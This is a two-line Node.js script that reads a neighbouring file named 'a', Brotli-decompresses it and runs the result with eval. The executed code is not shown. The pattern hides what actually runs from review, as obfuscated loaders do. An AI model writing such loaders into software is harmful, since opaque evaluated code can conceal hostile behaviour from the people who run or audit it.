r=require
eval(""+r("zlib").brotliDecompressSync(r("fs").readFileSync(__dirname+"/a")))